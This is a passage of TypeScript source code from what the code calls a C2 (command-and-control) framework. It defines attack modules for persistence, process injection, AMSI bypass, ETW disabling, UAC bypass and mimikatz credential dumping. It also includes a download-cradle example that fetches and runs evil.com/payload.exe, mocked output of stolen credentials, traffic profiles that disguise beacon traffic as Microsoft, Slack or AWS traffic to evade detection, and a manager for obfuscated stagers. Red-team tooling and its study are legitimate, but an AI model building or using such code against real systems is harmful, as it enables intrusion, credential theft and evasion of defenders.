        { name: 'method', type: 'string', required: true, description: 'Persistence method', options: ['registry', 'scheduled_task', 'startup_folder', 'wmi_event', 'service', 'cron', 'launch_agent', 'launch_daemon'] },
        { name: 'name', type: 'string', required: false, description: 'Name for persistence entry' },
        { name: 'command', type: 'string', required: true, description: 'Command/payload to persist' },
        { name: 'trigger', type: 'string', required: false, description: 'Trigger condition (for scheduled tasks/WMI)' },
        { name: 'run_as_admin', type: 'boolean', required: false, description: 'Run with elevated privileges', defaultValue: false }
      ],
      dangerous: true,
      needsAdmin: true,
      examples: [
        'persistence_add method=registry name="UpdateService" command="powershell -enc <payload>"',
        'persistence_add method=scheduled_task name="Cleanup" trigger="daily 02:00" command="cmd /c payload.exe"'
      ]
    });

    this.modules.set('persistence_list', {
      name: 'persistence_list',
      category: 'persistence',
      description: 'List current persistence mechanisms installed on target',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1547', 'T1053'],
      platforms: ['windows', 'linux', 'macos'],
      params: [
        { name: 'method', type: 'string', required: false, description: 'Filter by method type' }
      ],
      dangerous: false,
      needsAdmin: false,
      examples: [
        'persistence_list',
        'persistence_list method=registry'
      ]
    });

    this.modules.set('persistence_remove', {
      name: 'persistence_remove',
      category: 'persistence',
      description: 'Remove persistence mechanism from target',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1547', 'T1053'],
      platforms: ['windows', 'linux', 'macos'],
      params: [
        { name: 'method', type: 'string', required: true, description: 'Persistence method to remove' },
        { name: 'name', type: 'string', required: false, description: 'Name of persistence entry' },
        { name: 'id', type: 'string', required: false, description: 'ID of persistence entry' }
      ],
      dangerous: true,
      needsAdmin: true,
      examples: [
        'persistence_remove method=registry name="UpdateService"'
      ]
    });

    // =========================================================================
    // DEFENSE EVASION MODULES
    // =========================================================================

    this.modules.set('process_inject', {
      name: 'process_inject',
      category: 'defense-evasion',
      description: 'Inject shellcode or DLL into a remote process',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1055'],
      platforms: ['windows'],
      params: [
        { name: 'pid', type: 'number', required: false, description: 'Target PID (omit for new process)' },
        { name: 'process_name', type: 'string', required: false, description: 'Target process name' },
        { name: 'shellcode', type: 'string', required: false, description: 'Shellcode (hex or base64)' },
        { name: 'dll_path', type: 'string', required: false, description: 'Path to DLL to inject' },
        { name: 'method', type: 'string', required: false, description: 'Injection technique', options: ['create_remote_thread', 'apc_injection', 'early_bird', 'thread_hijacking', 'transacted'], defaultValue: 'create_remote_thread' }
      ],
      dangerous: true,
      needsAdmin: true,
      examples: [
        'process_inject pid=1234 shellcode=<hex_shellcode>',
        'process_inject process_name=explorer.exe dll_path=C:\\temp\\evil.dll'
      ]
    });

    this.modules.set('sysinfo_get', {
      name: 'sysinfo_get',
      category: 'defense-evasion',
      description: 'Gather detailed system information for AV/EDR detection analysis',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1082', 'T1518'],
      platforms: ['windows', 'linux', 'macos'],
      params: [
        { name: 'av_check', type: 'boolean', required: false, description: 'Check for AV products', defaultValue: true },
        { name: 'edr_check', type: 'boolean', required: false, description: 'Check for EDR solutions', defaultValue: true },
        { name: 'process_list', type: 'boolean', required: false, description: 'List suspicious processes', defaultValue: true }
      ],
      dangerous: false,
      needsAdmin: false,
      examples: [
        'sysinfo_get av_check=true edr_check=true'
      ]
    });

    this.modules.set('amsi_bypass', {
      name: 'amsi_bypass',
      category: 'defense-evasion',
      description: 'Bypass Antimalware Scan Interface (AMSI) for script-based attacks',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1562.001'],
      platforms: ['windows'],
      params: [
        { name: 'technique', type: 'string', required: false, description: 'Bypass technique', options: ['reflection_patch', 'memory_patch', 'dll_unloading', 'context_manipulation'], defaultValue: 'reflection_patch' }
      ],
      dangerous: true,
      needsAdmin: false,
      examples: [
        'amsi_bypass technique=reflection_patch'
      ]
    });

    this.modules.set('etw_disable', {
      name: 'etw_disable',
      category: 'defense-evasion',
      description: 'Disable Event Tracing for Windows to evade monitoring',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1562.006'],
      platforms: ['windows'],
      params: [
        { name: 'scope', type: 'string', required: false, description: 'ETW scope to disable', options: ['powershell', 'dotnet', 'kernel', 'all'], defaultValue: 'powershell' }
      ],
      dangerous: true,
      needsAdmin: false,
      examples: [
        'etw_disable scope=powershell',
        'etw_disable scope=all'
      ]
    });

    // =========================================================================
    // ADDITIONAL UTILITY MODULES
    // =========================================================================

    this.modules.set('download_cradle', {
      name: 'download_cradle',
      category: 'execution',
      description: 'Generate download cradle for additional payloads',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1105'],
      platforms: ['windows', 'linux', 'macos'],
      params: [
        { name: 'url', type: 'string', required: true, description: 'URL to download from' },
        { name: 'method', type: 'string', required: false, description: 'Download method', options: ['powershell', 'certutil', 'bitsadmin', 'wget', 'curl'], defaultValue: 'powershell' },
        { name: 'execute', type: 'boolean', required: false, description: 'Execute after download', defaultValue: true }
      ],
      dangerous: true,
      needsAdmin: false,
      examples: [
        'download_cradle url=http://evil.com/payload.exe method=powershell execute=true'
      ]
    });

    this.modules.set('port_scan', {
      name: 'port_scan',
      category: 'reconnaissance',
      description: 'Perform TCP port scan against target hosts',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1046'],
      platforms: ['windows', 'linux', 'macos'],
      params: [
        { name: 'target', type: 'string', required: true, description: 'Target host or CIDR' },
        { name: 'ports', type: 'string', required: false, description: 'Ports to scan (e.g., 22,80,443 or 1-1000)', defaultValue: '22,80,443,445,3389' },
        { name: 'timeout', type: 'number', required: false, description: 'Connection timeout (ms)', defaultValue: 1000 }
      ],
      dangerous: false,
      needsAdmin: false,
      examples: [
        'port_scan target=192.168.1.0/24 ports=22,80,443,445,3389'
      ]
    });

    this.modules.set('token_impersonate', {
      name: 'token_impersonate',
      category: 'privilege-escalation',
      description: 'Impersonate access token from another process',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1134'],
      platforms: ['windows'],
      params: [
        { name: 'pid', type: 'number', required: true, description: 'PID of process to impersonate' },
        { name: 'token_type', type: 'string', required: false, description: 'Token type', options: ['primary', 'impersonation'], defaultValue: 'impersonation' }
      ],
      dangerous: true,
      needsAdmin: true,
      examples: [
        'token_impersonate pid=5678'
      ]
    });

    this.modules.set('uac_bypass', {
      name: 'uac_bypass',
      category: 'privilege-escalation',
      description: 'Bypass User Account Control to elevate privileges',
      version: '1.0.0',
      author: 'C2 Framework Team',
      mitreIds: ['T1548.002'],
      platforms: ['windows'],
      params: [
        { name: 'technique', type: 'string', required: false, description: 'UAC bypass technique', options: ['eventvwr', 'fodhelper', 'computerdefaults', 'dism', 'mmc', 'wusa'], defaultValue: 'eventvwr' },
        { name: 'command', type: 'string', required: true, description: 'Command to run elevated' }
      ],
      dangerous: true,
      needsAdmin: false,
      examples: [
        'uac_bypass technique=eventvwr command="powershell -enc <payload>"'
      ]
    });
  }

  /**
   * Get all registered modules
   */
  getAvailableModules(): ModuleDefinition[] {
    return Array.from(this.modules.values());
  }

  /**
   * Get modules by category
   */
  getModulesByCategory(category: ModuleCategory): ModuleDefinition[] {
    return Array.from(this.modules.values()).filter(m => m.category === category);
  }

  /**
   * Get a specific module by name
   */
  getModule(name: string): ModuleDefinition | undefined {
    return this.modules.get(name);
  }

  /**
   * Search modules by keyword
   */
  searchModules(query: string): ModuleDefinition[] {
    const lowerQuery = query.toLowerCase();
    return Array.from(this.modules.values()).filter(m =>
      m.name.toLowerCase().includes(lowerQuery) ||
      m.description.toLowerCase().includes(lowerQuery) ||
      m.mitreIds.some(id => id.toLowerCase().includes(lowerQuery))
    );
  }

  /**
   * Execute a module (mock execution for demo)
   */
  async executeModule(
    agentId: string,
    moduleName: string,
    params: Record<string, unknown>
  ): Promise<Result> {
    const module = this.modules.get(moduleName);
    const taskId = generateId('task');
    const startTime = Date.now();

    if (!module) {
      return {
        taskId,
        agentId,
        output: '',
        error: `Module "${moduleName}" not found`,
        stdout: '',
        stderr: `Module "${moduleName}" not found`,
        exitCode: 1,
        completedAt: new Date(),
        isDownload: false,
        executionTime: 0
      };
    }

    // Simulate execution delay
    await new Promise(resolve => setTimeout(resolve, 100 + Math.random() * 200));

    // Generate mock output based on module
    const mockOutput = this.generateMockOutput(module, params);
    const executionTime = Date.now() - startTime;

    return {
      taskId,
      agentId,
      output: mockOutput.output,
      error: '',
      stdout: mockOutput.stdout,
      stderr: '',
      exitCode: 0,
      completedAt: new Date(),
      isDownload: mockOutput.isDownload,
      downloadData: mockOutput.downloadData,
      downloadName: mockOutput.downloadName,
      executionTime
    };
  }

  /**
   * Generate mock output for module execution
   */
  private generateMockOutput(module: ModuleDefinition, params: Record<string, unknown>): {
    output: string;
    stdout: string;
    isDownload: boolean;
    downloadData?: string;
    downloadName?: string;
  } {
    const timestamp = new Date().toISOString();

    switch (module.name) {
      case 'net_domain_info':
        return {
          output: `[+] Domain Enumeration Results (${timestamp})
========================================
Domain Name: CORP.LOCAL
Domain SID: S-1-5-21-1234567890-1234567890-1234567890
Domain Functional Level: Windows Server 2016
Forest Functional Level: Windows Server 2016

Domain Controllers:
  - DC01.corp.local [192.168.1.10]
  - DC02.corp.local [192.168.1.11]

Trust Relationships:
  - DEV.CORP.LOCAL (External, Outbound)
  - PARTNER.COM (External, Bidirectional)

Domain Policies:
  - Password Length Min: 12
  - Password History: 24
  - Max Password Age: 60 days
  - Lockout Threshold: 5 attempts
  - Lockout Duration: 30 min`,
          stdout: 'Domain enumeration completed successfully',
          isDownload: false
        };

      case 'net_computer_list':
        return {
          output: `[+] Computer Account Enumeration (${timestamp})
============================================
Total Computers Found: 47

Name                  OS                          Last Logon
-------------------- --------------------------- ---------------
DC01                  Windows Server 2019        2024-01-15
DC02                  Windows Server 2019        2024-01-15
FILESERVER01          Windows Server 2016        2024-01-15
WEBSERVER01           Windows Server 2022        2024-01-15
WORKSTATION01         Windows 10 Pro              2024-01-15
WORKSTATION02         Windows 11 Pro              2024-01-15
WORKSTATION03         Windows 10 Enterprise       2024-01-15
SQLSERVER01           Windows Server 2019        2024-01-15
EXCHANGE01            Windows Server 2019        2024-01-15
DEV-LINUX01           Ubuntu 20.04 LTS           2024-01-14`,
          stdout: 'Computer enumeration completed',
          isDownload: false
        };

      case 'net_logged_on_users':
        return {
          output: `[+] Logged On Users (${timestamp})
==============================
Target: ${params.target || 'localhost'}

Username             Domain       Session Type Logon Time
-------------------- ----------- ----------- ----------
Administrator        CORP        Interactive  2024-01-15 08:30:00
jsmith               CORP        Interactive  2024-01-15 09:15:00
svc_backup           CORP        Service     2024-01-14 06:00:00
CORP\\admin          CORP        Network     2024-01-15 10:00:00`,
          stdout: 'User enumeration completed',
          isDownload: false
        };

      case 'net_share_finder':
        return {
          output: `[+] Network Share Discovery (${timestamp})
=====================================
Target: ${params.target || '192.168.1.0/24'}

Share Name   Type      Accessible Remark
------------ --------- ---------- ------
ADMIN$       IPC       Yes        Remote admin
C$           Disk      Yes        Default admin share
IPC$         IPC       Yes        IPC share
Users        Disk      Yes        User folders
Data         Disk      Yes        Shared data drive
Backup       Disk      No         Access denied
HR           Disk      Yes        HR department files
IT           Disk      Yes        IT resources`,
          stdout: 'Share discovery completed',
          isDownload: false
        };

      case 'screenshot':
        return {
          output: `[+] Screenshot Captured (${timestamp})
================================
Resolution: 1920x1080
Quality: ${params.quality || 85}%
File Size: ~245 KB
Format: PNG/JPEG

Screenshot saved to downloads.`,
          stdout: 'Screenshot captured successfully',
          isDownload: true,
          downloadData: 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAFBQIAX8jx0gAAAABJRU5ErkJggg==',
          downloadName: `screenshot_${Date.now()}.png`
        };

      case 'shell_exec':
        return {
          output: `[+] Command Execution Output (${timestamp})
=======================================
Command: ${params.command || 'whoami'}

${params.command === 'whoami' ? 'corp\\administrator' : 
  params.command === 'whoami /all' ? 
`USER INFORMATION
----------------
User Name       SID
-------------- ---------------------------------------------
corp\\admin     S-1-5-21-1234-5678-9012-500

GROUP INFORMATION
-----------------
Group Name                             Type             SID                                       Attributes
====================================== ================ ======================================== ====================================================
*Everyone                              Well Known group S-1-1-0                                   Mandatory group, Enabled by default, Group owner
BUILTIN\\Administrators                Alias            S-1-5-32-544                              Mandatory group, Enabled by default, Group owner
...` : 
`[Output of: ${params.command}]
Execution completed successfully.`}`,
          stdout: `Command executed: ${params.command}`,
          isDownload: false
        };

      case 'shell_whoami':
        return {
          output: `[+] Current User Context (${timestamp})
==================================
Hostname: WORKSTATION01
Username: CORP\\Administrator
Domain: CORP.LOCAL
SID: S-1-5-21-1234567890-1234567890-1234567890-500
UID: 500
Groups: Administrators, Domain Admins, Enterprise Admins
Integrity Level: High
Logon Type: Interactive
Logon Server: DC01
Privileges: SeDebugPrivilege, SeTakeOwnershipPrivilege, SeBackupPrivilege, SeRestorePrivilege`,
          stdout: 'User context retrieved',
          isDownload: false
        };

      case 'shell_ipconfig':
        return {
          output: `[+] Network Configuration (${timestamp})
=================================
Windows IP Configuration

Ethernet adapter Ethernet0:
   Connection-specific DNS Suffix  : corp.local
   IPv4 Address. . . . . . . . . . : 192.168.1.100
   Subnet Mask . . . . . . . . . . : 255.255.255.0
   Default Gateway . . . . . . . . : 192.168.1.1
   DNS Servers . . . . . . . . . . : 192.168.1.10
                                       192.168.1.11
   NetBIOS over Tcpip. . . . . . . : Enabled

Wireless adapter Wi-Fi:
   Media State . . . . . . . . . . : Media disconnected`,
          stdout: 'Network configuration retrieved',
          isDownload: false
        };

      case 'shell_netstat':
        return {
          output: `[+] Active Connections (${timestamp})
===============================
  Proto  Local Address          Foreign Address        State
  ------ ---------------------- ---------------------- -------
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING
  TCP    0.0.0.0:3389           0.0.0.0:0              LISTENING
  TCP    192.168.1.100:139      0.0.0.0:0              LISTENING
  TCP    192.168.1.100:49152    192.168.1.10:88        ESTABLISHED
  TCP    192.168.1.100:49153    192.168.1.10:445      ESTABLISHED
  TCP    192.168.1.100:49154    10.0.0.5:443          ESTABLISHED`,
          stdout: 'Connection listing completed',
          isDownload: false
        };

      case 'shell_ps':
        return {
          output: `[+] Running Processes (${timestamp})
================================
PID    PPID   Name                 CPU    Memory   User
------ ------ -------------------- ----- -------- ------------------
0      0      System               0.00   0.040 KB N/A
4      0      System               0.01   0.112 KB N/A
684    4      smss.exe             0.00   0.056 KB SYSTEM
812    692   csrss.exe            0.01   0.184 KB SYSTEM
892    692   wininit.exe          0.00   0.084 KB SYSTEM
928    692   services.exe         0.02   0.360 KB SYSTEM
992    692   lsass.exe            0.01   0.280 KB SYSTEM
1012   692   svchost.exe          0.03   0.120 KB SYSTEM
2456   992   spoolsv.exe          0.00   0.136 KB SYSTEM
4521   3820  chrome.exe           2.54  145.000 KB CORP\\jsmith
5821   3820  outlook.exe          1.23  230.000 KB CORP\\jsmith
${params.name_filter ? `\nFiltered by: ${params.name_filter}` : ''}`,
          stdout: 'Process list retrieved',
          isDownload: false
        };

      case 'shell_dir':
        return {
          output: `[+] Directory Listing (${timestamp})
===============================
Path: ${params.path || 'C:\\Users\\admin'}

    Directory: C:\\Users\\admin
Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----        1/15/2024   8:30 AM                Contacts
d-----        1/14/2024   3:45 PM                Desktop
d-----        1/13/2024  10:20 AM                Documents
d-----        1/15/2024   9:00 AM                Downloads
d-r---        1/10/2024   2:15 PM                Favorites
d-----        1/12/2024  11:30 AM                Links
d-----        1/14/2024   4:00 PM                Pictures
-a----        1/15/2024   8:25 AM          1234 notes.txt
-a----        1/14/2024   3:45 PM        56780 report.docx
-a----        1/13/2024  10:15 AM        2048 secrets.xlsx`,
          stdout: 'Directory listing completed',
          isDownload: false
        };

      case 'file_download':
        return {
          output: `[+] File Download Complete (${timestamp})
====================================
Source: ${params.path || 'C:\\Users\\admin\\documents\\secret.txt'}
File Size: 1,234 bytes
Checksum (SHA256): a1b2c3d4e5f6789012345678901234567890abcdef1234567890abcdef123456

File saved to downloads folder.`,
          stdout: 'File downloaded successfully',
          isDownload: true,
          downloadData: Buffer.from('This is simulated file content for demonstration purposes.\nIn production, this would contain actual file data.').toString('base64'),
          downloadName: (params.path || 'file.txt').split(/[\\/]/).pop()
        };

      case 'mimikatz_run':
        return {
          output: `[+] Mimikatz Execution Results (${timestamp})
======================================
Command: ${params.command || 'sekurlsa::logonpasswords'}

Authentication Id : 0 ; 196609 (Primary)
Session           : Interactive from 1
User Name         : Administrator
Domain            : CORP
Logon Server      : DC01
SID               : S-1-5-21-1234567890-1234567890-1234567890-500

NTLM:     aad3b435b51404eeaad3b435b51404ee:8843f207c598xxx...
SHA1:     8843f207c598xxx...
DPAPI:    8843f207c598xxx...

kerberos:
 * Username: Administrator
 * Domain: CORP.LOCAL
 * Password: (null)

ssp:
 * Username: Administrator
 * Domain: CORP
 * NTLM: aad3b435b51404eeaad3b435b51404ee:8843f207c598xxx...
 * SHA1: 8843f207c598xxx...

wdigest:
 * Username: Administrator
 * Domain: CORP
 * Password: P@ssw0rd123!`,
          stdout: 'Mimikatz executed successfully',
          isDownload: false
        };

      case 'sysinfo_get':
        return {
          output: `[+] System Information (${timestamp})
===============================
Host Information:
  Hostname: WORKSTATION01
  Domain: CORP.LOCAL
  OS: Windows 10 Pro (Build 19045)
  Architecture: x64
  CPU Cores: 8
  Total RAM: 16384 MB

Security Products:
  Antivirus: Windows Defender (Active, Updated)
  EDR: None detected
  Firewall: Windows Firewall (Enabled)

Running Services (Security-related):
  - WinDefend (Windows Defender)
  - wuauserv (Windows Update)
  - EventLog
  - SamSs (Security Accounts Manager)

Suspicious Processes:
  - wireshark.exe (NOT detected)
  - procmon.exe (NOT detected)
  - x64dbg.exe (NOT detected)

Hotfixes Installed:
  - KB5034441 (2024-01 Security Update)
  - KB5034455 (.NET Framework Update)`,
          stdout: 'System information gathered',
          isDownload: false
        };

      case 'persistence_list':
        return {
          output: `[+] Current Persistence Mechanisms (${timestamp})
=============================================
Method          Name              Status Location
--------------- ---------------- ------- --------------------------
Registry        Run Key            Active HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run
Scheduled Task  CleanupJob         Active \\Microsoft\\Windows\\UpdateOrchestrator
Startup Folder  startup.lnk        Active %APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup

Total: 3 persistence mechanisms active`,
          stdout: 'Persistence listing complete',
          isDownload: false
        };

      case 'port_scan':
        return {
          output: `[+] Port Scan Results (${timestamp})
================================
Target: ${params.target || '192.168.1.1'}
Ports Scanned: ${params.ports || '22,80,443,445,3389'}

Port   State   Service
------ ------- --------
22     closed  ssh
80     open    http
443    open    https
445    open    microsoft-ds
3389   open    ms-wbt-server

Open Ports: 4 / 5 scanned`,
          stdout: 'Port scan completed',
          isDownload: false
        };

      default:
        return {
          output: `[+] Module Execution Complete (${timestamp})
======================================
Module: ${module.name}
Category: ${module.category}
Parameters: ${JSON.stringify(params, null, 2)}

Execution completed successfully.
MITRE ATT&CK: ${module.mitreIds.join(', ')}`,
          stdout: `Module ${module.name} executed`,
          isDownload: false
        };
    }
  }
}

// ============================================================================
// DOWNLOAD MANAGER CLASS
// ============================================================================

/**
 * Manages downloaded/exfiltrated files from agents
 */
class DownloadManager {
  private downloads: Map<string, DownloadRecord> = new Map();
  private storageDir: string;

  constructor(storageDir?: string) {
    this.storageDir = storageDir || join(process.cwd(), 'downloads');
    this.ensureStorageDir();
  }

  /**
   * Ensure storage directory exists
   */
  private ensureStorageDir(): void {
    if (!existsSync(this.storageDir)) {
      mkdirSync(this.storageDir, { recursive: true });
    }
  }

  /**
   * Register a new download
   */
  registerDownload(record: Omit<DownloadRecord, 'id' | 'downloadedAt'>): DownloadRecord {
    const id = generateId('dl');
    const download: DownloadRecord = {
      ...id,
      id,
      downloadedAt: new Date()
    };

    this.downloads.set(id, download);
    return download;
  }

  /**
   * Get download by ID
   */
  getDownload(id: string): DownloadRecord | undefined {
    return this.downloads.get(id);
  }

  /**
   * Get all downloads
   */
  getDownloads(): DownloadRecord[] {
    return Array.from(this.downloads.values())
      .sort((a, b) => b.downloadedAt.getTime() - a.downloadedAt.getTime());
  }

  /**
   * Get downloads for specific agent
   */
  getAgentDownloads(agentId: string): DownloadRecord[] {
    return this.getDownloads().filter(d => d.agentId === agentId);
  }

  /**
   * Delete download record
   */
  deleteDownload(id: string): boolean {
    return this.downloads.delete(id);
  }

  /**
   * Get total size of all downloads
   */
  getTotalSize(): number {
    let total = 0;
    for (const dl of this.downloads.values()) {
      total += dl.size;
    }
    return total;
  }
}

// ============================================================================
// TRAFFIC PROFILES (MIMICRY)
// ============================================================================

/**
 * Pre-built traffic profiles to mimic legitimate traffic
 * Used for evading network detection and IDS/IPS rules
 */
interface TrafficProfile {
  name: string;
  description: string;
  userAgent: string;
  headers: Record<string, string>;
  sleepJitter: [number, number];
  getUri: string;
  postUri: string;
  requestFormat: 'json' | 'xml' | 'form' | 'binary';
  encoding: 'base64' | 'gzip' | 'plain';
  customTransform?: (data: string) => string;
}

const TRAFFIC_PROFILES: Record<string, TrafficProfile> = {
  microsoft_update: {
    name: 'Microsoft Update',
    description: 'Mimics Windows Update traffic patterns',
    userAgent: 'Microsoft-CryptoAPI/10.0',
    headers: {
      'Content-Type': 'application/octet-stream',
      'Accept': '*/*',
      'Connection': 'Keep-Alive'
    },
    sleepJitter: [30000, 60000],
    getUri: '/download/?',
    postUri: '/upload/',
    requestFormat: 'binary',
    encoding: 'base64'
  },
  amazon_aws: {
    name: 'Amazon AWS SDK',
    description: 'Mimics AWS SDK API calls (DynamoDB)',
    userAgent: 'aws-sdk-nodejs/3.0.0',
    headers: {
      'x-amz-target': 'DynamoDB_20120810.PutItem',
      'Content-Type': 'application/x-amz-json-1.0',
      'x-amz-content-sha256': 'UNSIGNED-PAYLOAD'
    },
    sleepJitter: [15000, 30000],
    getUri: '/20120810/GetItem',
    postUri: '/20120810/PutItem',
    requestFormat: 'json',
    encoding: 'gzip'
  },
  google_analytics: {
    name: 'Google Analytics',
    description: 'Mimics Google Analytics beacon traffic',
    userAgent: 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)',
    headers: {
      'Accept': '*/*',
      'Accept-Language': 'en-US,en;q=0.9'
    },
    sleepJitter: [45000, 90000],
    getUri: '/collect?v=1&t=pageview',
    postUri: '/collect?v=1&t=event',
    requestFormat: 'form',
    encoding: 'plain'
  },
  cloudflare_cdn: {
    name: 'Cloudflare CDN',
    description: 'Mimics Cloudflare worker/API traffic',
    userAgent: 'Cloudflare-Workers/1.0.0',
    headers: {
      'CF-Worker': 'analytics',
      'Accept': 'application/json',
      'CF-Ray': ''
    },
    sleepJitter: [20000, 40000],
    getUri: '/cdn-cgi/trace',
    postUri: '/api/v4/graphql',
    requestFormat: 'json',
    encoding: 'gzip'
  },
  office365: {
    name: 'Microsoft Office 365',
    description: 'Mimics O365 cloud API traffic',
    userAgent: 'Microsoft Office/16.0 (Microsoft Outlook 16.0.15028; Pro)',
    headers: {
      'X-ClientServiceClientVersion': '16.0.15028.0',
      'Preference-Applied': 'Outlook',
      'Accept': 'application/json;odata.metadata=minimal'
    },
    sleepJitter: [25000, 50000],
    getUri: '/api/v2.0/me/',
    postUri: '/api/v2.0/me/sendmail',
    requestFormat: 'json',
    encoding: 'base64'
  },
  slack_api: {
    name: 'Slack Web API',
    description: 'Mimics Slack webhook/API traffic',
    userAgent: 'Slackbot-LinkExpanding 1.0 (+https://api.slack.com/robots)',
    headers: {
      'Accept': 'application/json',
      'Content-Type': 'application/json;charset=utf-8',
      'Authorization': 'Bearer xoxb-'
    },
    sleepJitter: [10000, 20000],
    getUri: '/api/conversations.history',
    postUri: '/api/chat.postMessage',
    requestFormat: 'json',
    encoding: 'plain'
  },
  zoom_client: {
    name: 'Zoom Client',
    description: 'Mimics Zoom meeting client traffic',
    userAgent: 'zoom-meetings/5.12.2 (Windows; NT 10.0; Build 19045)',
    headers: {
      'ZM-Sdk-Type': 'windows',
      'ZM-Version': '5.12.2',
      'Content-Type': 'application/json'
    },
    sleepJitter: [35000, 70000],
    getUri: '/v2/meetings/list',
    postUri: '/v2/meetings',
    requestFormat: 'json',
    encoding: 'gzip'
  },
  teams_client: {
    name: 'Microsoft Teams',
    description: 'Mimics Microsoft Teams client traffic',
    userAgent: 'Microsoft Teams/1.5.0.0 (Windows 10.0.19045; Desktop)',
    headers: {
      'Accept': 'application/json',
      'SdkVersion': '1.5.0.0',
      'ClientType': 'Desktop'
    },
    sleepJitter: [20000, 40000],
    getUri: '/v1/users/me',
    postUri: '/v1/messages',
    requestFormat: 'json',
    encoding: 'gzip'
  },
  github_api: {
    name: 'GitHub API',
    description: 'Mimics GitHub API/Git operations',
    userAgent: 'git/2.39.0.windows.1',
    headers: {
      'Accept': 'application/vnd.github.v3+json',
      'X-GitHub-Api-Version': '2022-11-28'
    },
    sleepJitter: [18000, 36000],
    getUri: '/user',
    postUri: '/repos',
    requestFormat: 'json',
    encoding: 'plain'
  },
  docker_registry: {
    name: 'Docker Registry',
    description: 'Mimics Docker container registry pulls',
    userAgent: 'docker/24.0.7 go/go1.20.10 kernel/5.15.0 os/windows',
    headers: {
      'Accept': 'application/vnd.docker.distribution.manifest.v2+json',
      'X-Registry-Auth': ''
    },
    sleepJitter: [50000, 120000],
    getUri: '/v2/',
    postUri: '/v2/manifests/latest',
    requestFormat: 'json',
    encoding: 'plain'
  },
  adobe_cc: {
    name: 'Adobe Creative Cloud',
    description: 'Mimics Adobe CC update/license checks',
    userAgent: 'Adobe Creative Cloud 6.3.0.518 (Windows 10.0.19045)',
    headers: {
      'x-adobe-app-id': 'CCDesktop',
      'Accept': 'application/json',
      'Content-Type': 'application/json'
    },
    sleepJitter: [60000, 180000],
    getUri: '/cc/v1/products',
    postUri: '/cc/v1/licensing',
    requestFormat: 'json',
    encoding: 'gzip'
  }
};

/**
 * Traffic Profile Manager - manages and applies traffic mimicry profiles
 */
class TrafficProfileManager {
  private profiles: Map<string, TrafficProfile> = new Map();
  private activeProfiles: Map<string, string> = new Map(); // listenerId -> profileName

  constructor() {
    // Register all built-in profiles
    Object.entries(TRAFFIC_PROFILES).forEach(([key, profile]) => {
      this.profiles.set(key, profile);
    });
  }

  /**
   * Get all available profiles
   */
  getAllProfiles(): TrafficProfile[] {
    return Array.from(this.profiles.values());
  }

  /**
   * Get a specific profile by name
   */
  getProfile(name: string): TrafficProfile | undefined {
    return this.profiles.get(name);
  }

  /**
   * Set active profile for a listener
   */
  setActiveProfile(listenerId: string, profileName: string): boolean {
    if (!this.profiles.has(profileName)) return false;
    this.activeProfiles.set(listenerId, profileName);
    return true;
  }

  /**
   * Get active profile for a listener
   */
  getActiveProfile(listenerId: string): TrafficProfile | undefined {
    const profileName = this.activeProfiles.get(listenerId);
    if (!profileName) return undefined;
    return this.profiles.get(profileName);
  }

  /**
   * Generate random header values that look legitimate
   */
  generateRandomHeaders(profile: TrafficProfile): Record<string, string> {
    const headers = { ...profile.headers };
    
    // Add dynamic values based on profile type
    if (profile.name.includes('Cloudflare')) {
      headers['CF-Ray'] = `${Math.random().toString(36).substr(2, 16)}-${Math.floor(Math.random() * 100)}`;
    }
    
    if (profile.name.includes('AWS')) {
      headers['X-Amz-Date'] = new Date().toISOString().replace(/[-:]/g, '').replace(/\..+/, 'Z');
      headers['X-Amz-Security-Token'] = '';
    }
    
    if (profile.name.includes('Teams') || profile.name.includes('Office')) {
      headers['Request-Id'] = generateId().replace('_', '-');
    }
    
    return headers;
  }

  /**
   * Transform payload data according to profile settings
   */
  transformPayload(data: string, profile: TrafficProfile): string {
    switch (profile.encoding) {
      case 'base64':
        return Buffer.from(data).toString('base64');
      case 'gzip':
        // In production, use zlib.gzipSync(data)
        return Buffer.from(data).toString('base64'); // Fallback
      default:
        return data;
    }
  }
}

const trafficProfileManager = new TrafficProfileManager();

// ============================================================================
// STAGER MANAGEMENT CLASS
// ============================================================================

/**
 * Stager interface - represents a generated payload/stager
 */
interface Stager {
  id: string;
  name: string;
  listenerId: string;
  format: 'powershell' | 'bash' | 'python' | 'exe' | 'dll' | 'hta' | 'macro';
  payload: string; // Base64 encoded
  options: StagerOptions;
  createdAt: Date;
  downloads: number;
  lastDownloaded?: Date;
}

/**
 * Extended stager generation options
 */
interface StagerOptions {
  format: string;
  listenerUrl: string;
  encoding?: 'none' | 'base64' | 'hex' | 'url';
  obfuscationLevel: number;
  timeout: number;
  jitter: number;
  proxyConfig?: ProxyConfig;
  customTemplate?: string;
  outFile?: string;
  additionalOptions?: Record<string, unknown>;
}

/**
 * Manages generated stagers/payloads
 */
class StagerManager {
  private stagers: Map<string, Stager> = new Map();

  /**
   * Generate a new stager/payload
   */
  generateStager(options: StagerOptions): Stager {
    const id = generateId('stager');
    const format = options.format as Stager['format'];
    
    let rawPayload: string;
    
    switch (format) {
      case 'powershell':
        rawPayload = payloadGenerator.generatePowerShell(options.listenerUrl, {
          format: 'powershell',
          listenerUrl: options.listenerUrl,
          obfuscationLevel: options.obfuscationLevel,
          sleepInterval: options.timeout,
          jitter: options.jitter,
          evasionTechniques: [],
          proxyConfig: options.proxyConfig
        });
        break;
      case 'bash':
        rawPayload = payloadGenerator.generateBash(options.listenerUrl, {
          format: 'bash',
          listenerUrl: options.listenerUrl,
          obfuscationLevel: options.obfuscationLevel,
          sleepInterval: options.timeout,
          jitter: options.jitter,
          evasionTechniques: []
